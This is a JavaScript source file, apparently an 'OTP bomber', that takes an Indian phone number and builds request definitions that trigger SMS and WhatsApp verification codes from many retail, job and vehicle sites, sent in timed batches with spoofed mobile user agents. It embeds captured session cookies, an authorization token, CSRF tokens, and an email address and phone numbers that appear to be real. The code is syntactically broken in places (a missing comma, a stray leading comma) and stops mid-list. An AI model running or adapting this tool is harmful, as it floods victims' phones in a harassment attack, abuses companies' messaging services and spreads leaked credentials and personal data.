const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 2;
const BATCH_DELAY_MS = 1;

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [,
    a("Bonziapi","SMS","https://bonziapi.bonzicart.com/api/v1/buyer/auth/send-otp","POST",{"accept":"application/json, text/plain, */*","content-type":"application/json"},J({"phone":n,"purpose":"signup","fullName":"Vict Vugt"})),
    a("Allensolly","WhatsApp","https://allensolly.abfrl.in/api/abfrl","POST",{"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7"},J({"storeKey":"GET_OTP_MOBILE","method":"POST","pathParams":{},"queryParams":{},"data":{"brand":"as","customerId":0,"cartId":0,"fcmToken":"111","version":"1.2","validateHash":true,"geoLocation":{"latitude":343,"longitude":343},"latitude":0,"longitude":0,"deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7","devicetoken":"6caa977c545961aadf1c20694598e6c9.1797764559","sessionId":"6caa977c545961aadf1c20694598e6c9","utmSource":"","mobile":n,"supportonlynewerversion":1,"shopId":2,"brandShopIds":"5,2","mode":"register","currentDomain":"allensolly","smsType":"whatsapp","deviceId":"01a2931e-3660-7212-bd13-3557b3d703b7","deviceToken":"6caa977c545961aadf1c20694598e6c9.1797764559"}})),
    a("Allensolly","SMS","https://allensolly.abfrl.in/api/abfrl","POST",{"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7"},J({"storeKey":"GET_OTP_MOBILE","method":"POST","pathParams":{},"queryParams":{},"data":{"brand":"as","customerId":0,"cartId":0,"fcmToken":"111","version":"1.2","validateHash":true,"geoLocation":{"latitude":343,"longitude":343},"latitude":0,"longitude":0,"deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7","devicetoken":"6caa977c545961aadf1c20694598e6c9.1797764559","sessionId":"6caa977c545961aadf1c20694598e6c9","utmSource":"","mobile":n,"supportonlynewerversion":1,"shopId":2,"brandShopIds":"5,2","mode":"register","currentDomain":"allensolly","smsType":"sms","deviceId":"01a2931e-3660-7212-bd13-3557b3d703b7","deviceToken":"6caa977c545961aadf1c20694598e6c9.1797764559"}})),
    a("Partner-app","SMS","https://partner-app.valmo.in/api/valmo-partner-auth/1.0/user/login/request-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone_number":n})),
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3ALk2ipPfvRyI9UqP1CSmZoWw218xnAY5W.1JseBAlTR%2FwvDewV11Len4Jyafxi8iiYB2caGyJjzR8; _cfuvid=aDjDYBbt900MytLtU4I4e3z2BoR9Kk4UFgEZOqiJJok-1797765825.831048-1.0.1.1-bjupdS_xWi4LHd0J.UhIO.YUqcTF.09ZdqMiNCm5Qbg; cf_clearance=CvNNTA58Iy-rvzg4Cy6A5qt8Ep_-jIss7Qd7hKRh9YWuiF5WtcWCWy78G8HXwiw65slCrXzUnLMC0cWMktI6E-tT7gB2EzLMxBiYzNUB_Aq_sfmjzBl3ODVUudhA6Pn6LaIC2W4N8NTnbjHkRRvw6Z8Ba64xOQEFgrhDsUt6-LXqoYrXe81SMZWxk6hT5Clqqk7BBYCdmdcUpfzPt34duruQZFa-fII6XI29omEXu2bFJGI0W5peKobIiMc9dHrPJRq1Rdna2_AIBh-lq5ryfBJKspsh73SiSmnLFY-3C0PURTz-v93PWPkDJZTR72d-rOLFSSH4NtseRUs5rqsuecr8frmyjUKQqdfnQdPQN0tzjy4vhPqv1lWMoWNFLRJ_Hot1FCEx3plAVfqpQD4bMOXjHEcWAYSFrNrdtgg7_flo2Bz92JRKwJ_KTXh2D1Ds9EyvQBQB6GvpxOwkbykT_Ug5tJfThSSCaGehI5Kfyz4HVAJ_HKVMUzZy3nNU6Bb1KCOlHeHI1Z1knUmUp8V1zjn0TM3dMXTr8sDQ1XuFRni3EB0YlpGaGwq1jQ6gqwAem0LV4JiWJvDJ2bCaXYarZJ7UbZECDkl03mX65iLO8tBm3oF5ULirFFQpZrPZ0hPwOS1349LkGqnhMYDElZGNRsqdUQqTkMuwZ9fKIkO3bO4uAsvrzRbqjIL7X-9CFRmT6o4KvDH5UAmfkWKQe7Jw6IDG2xeoMF1AzMo4LBu7-H2r4RTom6eanM1wKwMdUtsjsb8TBq0QF_Kw0P1Fsnq05Rm1m-rfBL8R2SoMRrLaOgJyiSWqnDdjte06SWTwKhuBrR-5cRcKTeCFOEmdQDWuMFq_h_KDnfouCkczFnz4tC5UU-bWtkjdjQXTqZi6suM2c0B1lWW4CJfMyRAI2Y_3YHL9qOdqC_QO0Zle2uAPUvi3CXG1ICkCJK5nP5IBygOE9N0rwi1IxjrZ0lm2v-4b2DQASSq7gPvnfvyftEAchReIjSouyOqk0KXeoVJH3Oeju1o1hYZ3ccpCjqE5obO7H2eYihj7z0DmYfNPwvx3pKVS6a7xBnUE1M6zg82YAg; __cf_bm=XybqQzUIa_Va6K6Iwjqae.QP.rMHsQGUpZl0LN1p7eo-1797765830.4749768-1.0.1.1-Y_ifRdpoe09_iv2oJJIzWxANfbGDJHM.eXsU0Q1Xzr8xOFumxeuI9_1qlnXZBi3xG9OXNOS2k2V8iv7jYQpc0MU1en3E2IfAAqfbx7X6Kc2x7U4vpC64tRi64zt3kAy5; _clsk=1auu95r%5E1797766226851%5E2%5E1%5Er.clarity.ms%2Fcollect","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/?srsltid=AY6E9616BYIA3qqJFLFdSxpDMWqrfaqcb-hrgzhPkxadQMWepy45VsJz","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("M","SMS","https://m.naaptol.com/faces/jsp/ajax/ajax.jsp","POST",{"accept":"application/json, text/javascript, */*; q=0.01","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","cookie":"JSESSIONID=server1_cookie~D1A8DCC321D5786CB4D75ABF906CCB8A.frontend_node1; NT-language=1; rzp_unified_session_id=UEHgtHXhzaCAdM; CAMPAIGN_COOKIE=5-Organic-Org-Organic; _gcl_au=1.1.624431314.1797766063; app-install-promo-popup-close=1","origin":"https://m.naaptol.com","referer":"https://m.naaptol.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","x-requested-with":"XMLHttpRequest"},`actionname=checkMobileUserExistsForTvApp&mobile=${n}`),
    a("Mystore","SMS","https://www.mystore.in/api/1/entity/ms.users/_/sendOtp?new_otp_flow=1","PUT",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"admin_token=s%3ALk2ipPfvRyI9UqP1CSmZoWw218xnAY5W.1JseBAlTR%2FwvDewV11Len4Jyafxi8iiYB2caGyJjzR8; _cfuvid=aDjDYBbt900MytLtU4I4e3z2BoR9Kk4UFgEZOqiJJok-1797765825.831048-1.0.1.1-bjupdS_xWi4LHd0J.UhIO.YUqcTF.09ZdqMiNCm5Qbg; cf_clearance=CvNNTA58Iy-rvzg4Cy6A5qt8Ep_-jIss7Qd7hKRh9YWuiF5WtcWCWy78G8HXwiw65slCrXzUnLMC0cWMktI6E-tT7gB2EzLMxBiYzNUB_Aq_sfmjzBl3ODVUudhA6Pn6LaIC2W4N8NTnbjHkRRvw6Z8Ba64xOQEFgrhDsUt6-LXqoYrXe81SMZWxk6hT5Clqqk7BBYCdmdcUpfzPt34duruQZFa-fII6XI29omEXu2bFJGI0W5peKobIiMc9dHrPJRq1Rdna2_AIBh-lq5ryfBJKspsh73SiSmnLFY-3C0PURTz-v93PWPkDJZTR72d-rOLFSSH4NtseRUs5rqsuecr8frmyjUKQqdfnQdPQN0tzjy4vhPqv1lWMoWNFLRJ_Hot1FCEx3plAVfqpQD4bMOXjHEcWAYSFrNrdtgg7_flo2Bz92JRKwJ_KTXh2D1Ds9EyvQBQB6GvpxOwkbykT_Ug5tJfThSSCaGehI5Kfyz4HVAJ_HKVMUzZy3nNU6Bb1KCOlHeHI1Z1knUmUp8V1zjn0TM3dMXTr8sDQ1XuFRni3EB0YlpGaGwq1jQ6gqwAem0LV4JiWJvDJ2bCaXYarZJ7UbZECDkl03mX65iLO8tBm3oF5ULirFFQpZrPZ0hPwOS1349LkGqnhMYDElZGNRsqdUQqTkMuwZ9fKIkO3bO4uAsvrzRbqjIL7X-9CFRmT6o4KvDH5UAmfkWKQe7Jw6IDG2xeoMF1AzMo4LBu7-H2r4RTom6eanM1wKwMdUtsjsb8TBq0QF_Kw0P1Fsnq05Rm1m-rfBL8R2SoMRrLaOgJyiSWqnDdjte06SWTwKhuBrR-5cRcKTeCFOEmdQDWuMFq_h_KDnfouCkczFnz4tC5UU-bWtkjdjQXTqZi6suM2c0B1lWW4CJfMyRAI2Y_3YHL9qOdqC_QO0Zle2uAPUvi3CXG1ICkCJK5nP5IBygOE9N0rwi1IxjrZ0lm2v-4b2DQASSq7gPvnfvyftEAchReIjSouyOqk0KXeoVJH3Oeju1o1hYZ3ccpCjqE5obO7H2eYihj7z0DmYfNPwvx3pKVS6a7xBnUE1M6zg82YAg; __cf_bm=XybqQzUIa_Va6K6Iwjqae.QP.rMHsQGUpZl0LN1p7eo-1797765830.4749768-1.0.1.1-Y_ifRdpoe09_iv2oJJIzWxANfbGDJHM.eXsU0Q1Xzr8xOFumxeuI9_1qlnXZBi3xG9OXNOS2k2V8iv7jYQpc0MU1en3E2IfAAqfbx7X6Kc2x7U4vpC64tRi64zt3kAy5; _clsk=1auu95r%5E1797765832463%5E1%5E1%5Er.clarity.ms%2Fcollect","origin":"https://www.mystore.in","referer":"https://www.mystore.in/dashboard/?srsltid=AY6E962iNOHIqDVt-g-wfj55n_6egXREp8pk2TmWj9laehQVXGZZiSYP","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"data":{"phone":`+91${n}`}})),
    a("Gkx","SMS","https://gkx.gokwik.co/v4/auth/otp/login/trigger","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","authorization":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJrZXkiOiJ1c2VyLWtleSIsImlhdCI6MTc5Nzc2NTU4OCwiZXhwIjoxNzk3NzY1NjQ4fQ.tUPQrThQ02B36f4-cguEja4YllhA4qP7oTXQZik8Mac","content-type":"application/json","origin":"https://pdp.gokwik.co","referer":"https://pdp.gokwik.co/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"phone":n,"country":"IN"})),
    a("Login","SMS","https://login.shopclues.com/user/loginviaotp?layout=mobile","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","cookie":"utm_source=Direct; AMCVS_2A451D0A60775CE80A495FC0%40AdobeOrg=1; __tr_jr=W3sidXRtcyI6Im9yZ2FuaWMiLCJ0cyI6IjIwMjYtMTItMjBUMTE6MDc6NTEuNTI0WiIsImVuYyI6InllcyJ9XQ==; __tr_luptv=1797764871526; AMCV_2A451D0A60775CE80A495FC0%40AdobeOrg=-1124106680%7CMCIDTS%7C20808%7CMCMID%7C01335366487925213058194570673267055608%7CMCAAMLH-1798369671%7C12%7CMCAAMB-1798369671%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1797772071s%7CNONE%7CMCAID%7CNONE%7CvVersion%7C5.2.0; zettata_threshold=1; check=true; AMCVS_20CC138653C6496B0A490D45%40AdobeOrg=1; mboxEdgeCluster=41; _gcl_au=1.1.139914411.1797764873; session=true; visit_st=1; s_cc=true; appFlag=1; cisession=gQfckF0X0qlmv%2BA1wIfu8IiCa%2Bn5P91iyJwG35%2Ftu1O%2FIob%2F68OY9bM3eVtflbfyM3X00Xbc3JC0W%2Bdi8lGgx07tiuRc1qmjZ9hxYuzD6kYy5c%2BvuyGLDx6DnGq8LFcM8x1D%2Bgn5y34F82YhYPU8%2B3k8KwX4CBzBhZtSiDnqgKq7ACdB4aEq5h67jIMN9ohUJLzigk6fMtFfa0KVmEV2zJOe7zwQAPVSNkPTw4tM66J%2Bz24nqjz9sl2xlQv%2BDEwV8hWJXPl2UJaQ4bYS3kmfBKoFogbhfSm9T3Lw2646o2J2cws3rbNx%2FLkI%2FtEo9xdtX49CmR86wgQ2Mc7p%2BNVNJiWwJ%2BB7%2B5fYKEYM0pM1guYRxjNTCE0GaLawTC%2BZWg68YQbcJkj2AjqLd%2F6SdTgNh%2Bi%2FfAC87iAvtSFSGHGZTvlsCD8ruG%2BZIeAlf2zwCCG3BXpRAivoDY8lwE%2FNYr90NOILk9rO%2BIZkwqpjtM98DKSkVUefW3gtOC%2F6bc%2FEQwSl; _clsk=1jfsmxn%5E1797764880038%5E1%5E1%5Eo.clarity.ms%2Fcollect; csrf_cookie_name=656e6ca92f8f717759e2fc4e28b54c43; ci_session=b049a71197f24414fce19cf4cc22db8d1183cb93; soa_signuplogin_token=428d5dd5f6ca3c85aa60a684b42cbc2cbd9865ab; soa_signuplogin_token_expiry=1797768479; soa_signuplogin_token_type=Bearer; source_7d=Direct; source_15d=Direct; source_30d=Direct; source_1d=Direct; AMCV_20CC138653C6496B0A490D45%40AdobeOrg=-637568504%7CMCIDTS%7C20808%7CMCMID%7C07828605739964948788845029849053827519%7CMCAAMLH-1798369682%7C12%7CMCAAMB-1798369682%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1797772082s%7CNONE%7CvVersion%7C5.1.1%7CMCAID%7CNONE; s_lgnc=success%7Cemail+password%7Cnew; SLDK=%7B%22email%22%3A%22lavkushsahu200%40gmail.com%22%2C%22phone%22%3A%229580760167%22%2C%22module%22%3A%22signup%22%7D; login_security_token=4750502146afb286dddf65509336d546I; mbox=session#3997f39c5a9f440bb646c95fb452e022#1797766939|PC#3997f39c5a9f440bb646c95fb452e022.41_0#1861009674; gpv=Login%20%7C%20Standard; gpv1=Login%20%7C%20Standard; gpv2=My%20Account%3ASign%20In; s_ppvl=Login%2520%257C%2520Standard%2C100%2C100%2C596%2C311%2C596%2C358%2C795%2C3.48%2CL; s_ppv=Login%2520%257C%2520Standard%2C100%2C100%2C596%2C311%2C596%2C358%2C795%2C3.48%2CL; s_nr=1797765083287-New; s_sq=clues-msite%3D%2526c.%2526a.%2526activitymap.%2526page%253DLogin%252520%25257C%252520Standard%2526link%253DLogin%252520via%252520OTP%2526region%253Dloginform%2526pageIDType%253D1%2526.activitymap%2526.a%2526.c%2526pid%253DLogin%252520%25257C%252520Standard%2526pidt%253D1%2526oid%253Dfunctiononclick%252528event%252529%25257BsignupLoginMobileMngr.doLoginViaOtp%252528this%252529%25253B%25257D%2526oidt%253D2%2526ot%253DBUTTON%26argildx-clues-msite%3D%2526c.%2526a.%2526activitymap.%2526page%253DHome%25253AMy%252520Account%2526link%253DLogin%2526region%253DBODY%2526pageIDType%253D1%2526.activitymap%2526.a%2526.c%2526pid%253DHome%25253AMy%252520Account%2526pidt%253D1%2526oid%253Dhttps%25253A%25252F%25252Fsmo.shopclues.com%25252Flogin%2526ot%253DA; signin_form=login_m_mobile_otp; SLDK_OTP=%7B%22user_login%22%3A%229580760167%22%2C%22module%22%3A%22login_via_otp%22%7D","origin":"https://login.shopclues.com","referer":"https://login.shopclues.com/?layout=mobile","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","x-requested-with":"XMLHttpRequest"},`user_login=${n}&lst=4750502146afb286dddf65509336d546I&csrf_test_name=656e6ca92f8f717759e2fc4e28b54c43`)
    a("Login","SMS","https://login.shopclues.com/user/signup?layout=mobile","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","cookie":"utm_source=Direct; AMCVS_2A451D0A60775CE80A495FC0%40AdobeOrg=1; __tr_jr=W3sidXRtcyI6Im9yZ2FuaWMiLCJ0cyI6IjIwMjYtMTItMjBUMTE6MDc6NTEuNTI0WiIsImVuYyI6InllcyJ9XQ==; __tr_luptv=1797764871526; AMCV_2A451D0A60775CE80A495FC0%40AdobeOrg=-1124106680%7CMCIDTS%7C20808%7CMCMID%7C01335366487925213058194570673267055608%7CMCAAMLH-1798369671%7C12%7CMCAAMB-1798369671%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1797772071s%7CNONE%7CMCAID%7CNONE%7CvVersion%7C5.2.0; zettata_threshold=1; check=true; AMCVS_20CC138653C6496B0A490D45%40AdobeOrg=1; mboxEdgeCluster=41; _gcl_au=1.1.139914411.1797764873; session=true; visit_st=1; s_cc=true; loginredirect=https%3A%2F%2Fsmo.shopclues.com%2Faccount; appFlag=1; cisession=gQfckF0X0qlmv%2BA1wIfu8IiCa%2Bn5P91iyJwG35%2Ftu1O%2FIob%2F68OY9bM3eVtflbfyM3X00Xbc3JC0W%2Bdi8lGgx07tiuRc1qmjZ9hxYuzD6kYy5c%2BvuyGLDx6DnGq8LFcM8x1D%2Bgn5y34F82YhYPU8%2B3k8KwX4CBzBhZtSiDnqgKq7ACdB4aEq5h67jIMN9ohUJLzigk6fMtFfa0KVmEV2zJOe7zwQAPVSNkPTw4tM66J%2Bz24nqjz9sl2xlQv%2BDEwV8hWJXPl2UJaQ4bYS3kmfBKoFogbhfSm9T3Lw2646o2J2cws3rbNx%2FLkI%2FtEo9xdtX49CmR86wgQ2Mc7p%2BNVNJiWwJ%2BB7%2B5fYKEYM0pM1guYRxjNTCE0GaLawTC%2BZWg68YQbcJkj2AjqLd%2F6SdTgNh%2Bi%2FfAC87iAvtSFSGHGZTvlsCD8ruG%2BZIeAlf2zwCCG3BXpRAivoDY8lwE%2FNYr90NOILk9rO%2BIZkwqpjtM98DKSkVUefW3gtOC%2F6bc%2FEQwSl; _clsk=1jfsmxn%5E1797764880038%5E1%5E1%5Eo.clarity.ms%2Fcollect; csrf_cookie_name=656e6ca92f8f717759e2fc4e28b54c43; ci_session=b049a71197f24414fce19cf4cc22db8d1183cb93; login_security_token=c66c265d38a92b7e721cddd3c5c39caf9; soa_signuplogin_token=428d5dd5f6ca3c85aa60a684b42cbc2cbd9865ab; soa_signuplogin_token_expiry=1797768479; soa_signuplogin_token_type=Bearer; source_7d=Direct; source_15d=Direct; source_30d=Direct; source_1d=Direct; AMCV_20CC138653C6496B0A490D45%40AdobeOrg=-637568504%7CMCIDTS%7C20808%7CMCMID%7C07828605739964948788845029849053827519%7CMCAAMLH-1798369682%7C12%7CMCAAMB-1798369682%7CRKhpRz8krg2tLO6pguXWp5olkAcUniQYPHaMWWgdJ3xzPWQmdj0y%7CMCOPTOUT-1797772082s%7CNONE%7CvVersion%7C5.1.1%7CMCAID%7CNONE; SLDK_OTP=%7B%22user_login%22%3A%229550760167%22%2C%22module%22%3A%22login_via_otp%22%7D; gpv=Registration%20%7C%20Standard; gpv1=Registration%20%7C%20Standard; gpv2=My%20Account%3ASign%20Up; s_ppvl=Registration%2520%257C%2520Standard%2C100%2C100%2C596%2C311%2C596%2C358%2C795%2C3.48%2CL; signin_form=m_registeration_normal; mbox=session#3997f39c5a9f440bb646c95fb452e022#1797766800|PC#3997f39c5a9f440bb646c95fb452e022.41_0#1861009674; s_ppv=Registration%2520%257C%2520Standard%2C100%2C100%2C596%2C311%2C596%2C358%2C795%2C3.48%2CL; s_nr=1797764948998-New; s_sq=clues-msite%3D%2526c.%2526a.%2526activitymap.%2526page%253DRegistration%252520%25257C%252520Standard%2526link%253DRegister%2526region%253Dregisterform%2526pageIDType%253D1%2526.activitymap%2526.a%2526.c%2526pid%253DRegistration%252520%25257C%252520Standard%2526pidt%253D1%2526oid%253Dfunctiononclick%252528event%252529%25257BsignupLoginMobileMngr.doRegistration%252528this%252529%25253B%25257D%2526oidt%253D2%2526ot%253DBUTTON%26argildx-clues-msite%3D%2526c.%2526a.%2526activitymap.%2526page%253DHome%25253AMy%252520Account%2526link%253DLogin%2526region%253DBODY%2526pageIDType%253D1%2526.activitymap%2526.a%2526.c%2526pid%253DHome%25253AMy%252520Account%2526pidt%253D1%2526oid%253Dhttps%25253A%25252F%25252Fsmo.shopclues.com%25252Flogin%2526ot%253DA","origin":"https://login.shopclues.com","referer":"https://login.shopclues.com/registration?layout=mobile","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36","x-requested-with":"XMLHttpRequest"},`email=lavkushsahu20%40gmail.com&phone=${n}&register_with_password=0&csrf_test_name=656e6ca92f8f717759e2fc4e28b54c43`),
    a("Peterengland","WhatsApp","https://peterengland.abfrl.in/api/abfrl","POST",{"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"ak_bmsc=AFA49842191EA20423CE27C5948B9993~000000000000000000000000000000~YAAQjY0sMVvvhH+iAQAA6ikekwK34xGzBKLOFfHhUU/JwGgbDAeK0oq+PAeh7JOpsWwQV5sYtiaYOlblQyTAg3CvCO7pc9j6uhQn0p/8TJqeZynaQR15ENMNjo9q0dJsK6iLs7K4l5YiXCW9EeCScg8sCf772XmEYMgChkBq9blgFWNkNcix9YbJzlHb83Tmb9dRgxN31+eWs5Swk1oH98gwIXiiq1hppWD4nuoGnfvTtPxz5k5ThNiA5vCWDV7AvBFjOfOw5weUFYx0RLQpi/0NgloiTHizoQpGFhWWY8tS5zmM7nTOFSHx/rsPguZMNIEOH4UGeCiFat6gm+fqYVn3OUakC2Rzz9xzEHOYk9/bZdrX5yES5Ly0jA7lRHk9t9IFtNdR8HxxvySTgWU3SLeTcMWlEyA=; PRODLATEST_BRAND=22504522; PRODdeviceInfo=7b226465766963656964223a2230316132393331652d333636302d373231322d626431332d333535376233643730336237222c22646576696365746f6b656e223a2236636161393737633534353936316161646631633230363934353938653663392e31373937373634353539222c2273657373696f6e4964223a223663616139373763353435393631616164663163323036393435393865366339227d; PRODBRAND_MAP=22504522; gbuuid=e91d5343-481b-4c9d-8c90-2383ebc4978a; _gcl_au=1.1.850974088.1797764563; __obref=008b8b55-e1ca-4720-804b-d927fffd0468; cebs=1; _ce.clock_data=1049%2C152.59.184.152%2C2%2Cb837718ffb5a3b4b1d9498234a1f1b0b%2CChrome%2CIN%2CDirect%20Traffic%2C; cebsp_=1; kndctr_049C6B575E31A8420A495F97_AdobeOrg_cluster=ind1; kndctr_049C6B575E31A8420A495F97_AdobeOrg_identity=CiYwMjY0NzA3NjQ3MzU4MjQ5NDQ5ODM0NDg3MzcyMzk0NDQwNTA2NFIRCLX9-JipNBgCKgRJTkQxMAHwAbX9-JipNA==; AMCV_049C6B575E31A8420A495F97%40AdobeOrg=MCMID|02647076473582494498344873723944405064; cto_bundle=9KdhyV9GRXNVbllyQTlaVCUyQllWQ3RzRCUyQkJvMUJkeHR2bHJ6SjNZJTJGTXRnJTJCRHZVTkJhYUFBT2QlMkJENlRpNWdzNFJWRWJGUUFqNWZmWXRweGZsYVZtR1AyUkV5WVJ5MCUyRm9EMU5NTDhwSk83akUlMkYlMkZMRHJ6SHFzcGNQNks0WGlDWkdsUmkybVo0Sm1xenZWMmdwWWlTVmVDa0lRQyUyQlElM0QlM0Q; _uetsid=e214bad0fc6411f1939cfb85b67a8094; _uetvid=e2164940fc6411f1b1fbbd0018ed5190; WZRK_G:WKK-57W-K66Z=5556587a1195416d8ea50ac6b4284bed; g_state={\"i_l\":0,\"i_ll\":1797764566332,\"i_b\":\"a0/3KY0ITaSu9Gsh11YNzoO5a2b4MBNGxJ1CPbPsNbc\",\"i_e\":{\"enable_itp_optimization\":24},\"i_et\":1797764566332}; _ce.seg.targeting=NoRgNA3gRA7FBc0B2BXAtgIwKYCcEAYwoBjFHHLJYgTwSgFUBlAESgF82xUAbbrlXv14BdIA; s_gpv=enter%20otp%20page; WZRK_S_WKK-57W-K66Z:WKK-57W-K66Z=%7B%22p%22%3A1%2C%22s%22%3A1797764564%2C%22t%22%3A1797764684%7D; _ce.s=v~e0e7f8dd205ce12baa6e45f22c08e4f809ad047a~vir~new~lva~1797764562990~vpv~0~v11.cs~417415~v11.s~e1add0f0-fc64-11f1-9a90-0b95e03eb6da~v11.vs~e0e7f8dd205ce12baa6e45f22c08e4f809ad047a~v11.sla~1797764563877~as~74.75213180341729~v11.wss~1797764563902~v11.ss~1797764563917~v11ls~e1add0f0-fc64-11f1-9a90-0b95e03eb6da~gtrk.la~mxvqq0qz~lcw~1797764762701","deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7","origin":"https://peterengland.abfrl.in","referer":"https://peterengland.abfrl.in/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"storeKey":"GET_OTP_MOBILE","method":"POST","pathParams":{},"queryParams":{},"data":{"brand":"pe","customerId":0,"cartId":0,"fcmToken":"111","version":"1.2","validateHash":true,"geoLocation":{"latitude":343,"longitude":343},"latitude":0,"longitude":0,"deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7","devicetoken":"6caa977c545961aadf1c20694598e6c9.1797764559","sessionId":"6caa977c545961aadf1c20694598e6c9","utmSource":"","mobile":n,"supportonlynewerversion":1,"shopId":5,"brandShopIds":"5","mode":"register","currentDomain":"peterengland","smsType":"whatsapp","deviceId":"01a2931e-3660-7212-bd13-3557b3d703b7","deviceToken":"6caa977c545961aadf1c20694598e6c9.1797764559"}})),
    a("Peterengland","SMS","https://peterengland.abfrl.in/api/abfrl","POST",{"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json","deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7"},J({"storeKey":"GET_OTP_MOBILE","method":"POST","pathParams":{},"queryParams":{},"data":{"brand":"pe","customerId":0,"cartId":0,"fcmToken":"111","version":"1.2","validateHash":true,"geoLocation":{"latitude":343,"longitude":343},"latitude":0,"longitude":0,"deviceid":"01a2931e-3660-7212-bd13-3557b3d703b7","devicetoken":"6caa977c545961aadf1c20694598e6c9.1797764559","sessionId":"6caa977c545961aadf1c20694598e6c9","utmSource":"","mobile":n,"supportonlynewerversion":1,"shopId":5,"brandShopIds":"5","mode":"register","currentDomain":"peterengland","smsType":"sms","deviceId":"01a2931e-3660-7212-bd13-3557b3d703b7","deviceToken":"6caa977c545961aadf1c20694598e6c9.1797764559"}})),
    a("Westside","SMS","https://www.westside.com/account/login.data","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded;charset=UTF-8"},`countryCode=91&phone=${n}&action=get-verify-otp`),
    a("Naukri","SMS","https://www.naukri.com/cloudgateway-mnr/recruiter-login-services/v0/login/mobile/sendOtp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"mobileNumber":`91-${n}`,"source":"rLogin"})),
    a("Heromotocorp","SMS","https://www.heromotocorp.com/content/hero-aem-website/in/en-in/my-account/good-life.externalLogin.json","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/x-www-form-urlencoded; charset=UTF-8","x-requested-with":"XMLHttpRequest","cookie":"affinity=\"854afb8a055bbc39\"; kndctr_154B7D2962E3DD940A495E75_AdobeOrg_identity=CiYwNTU4NTI0MzMyMDczOTc4NTA0ODYyMDY5MzA1MjAwNjIxNDQ0MVIRCLXC8JepNBgCKgRJTkQxMAGgAcfC8JepNLABAPABtcLwl6k0; kndctr_154B7D2962E3DD940A495E75_AdobeOrg_cluster=ind1; AMCV_154B7D2962E3DD940A495E75%40AdobeOrg=MCMID|05585243320739785048620693052006214441; JSESSIONID=node018nsv58ygdr1r1g8a7nsrtfc2f83.node0; s_vnc365=1829298331583%26vn%3D1; s_ivc=true; s_inv=0; s_ips=1029.6676025390625; s_tp=4685; __obref=bce78461-e8d4-4763-a13a-7e66b710cf9a; s_ppv=https%253A%252F%252Fwww.heromotocorp.com%252Fen-in%252Fmy-account%252Fgood-life.html%2C22%2C22%2C1029%2C2%2C15; s_nr30=1797762337056-New; s_tslv=1797762337062; _gcl_au=1.1.2090410916.1797762331.387527068.1797762344.1797762343","referer":"https://www.heromotocorp.com/en-in/my-account/good-life.html"},`mobileNumber=${n}`),
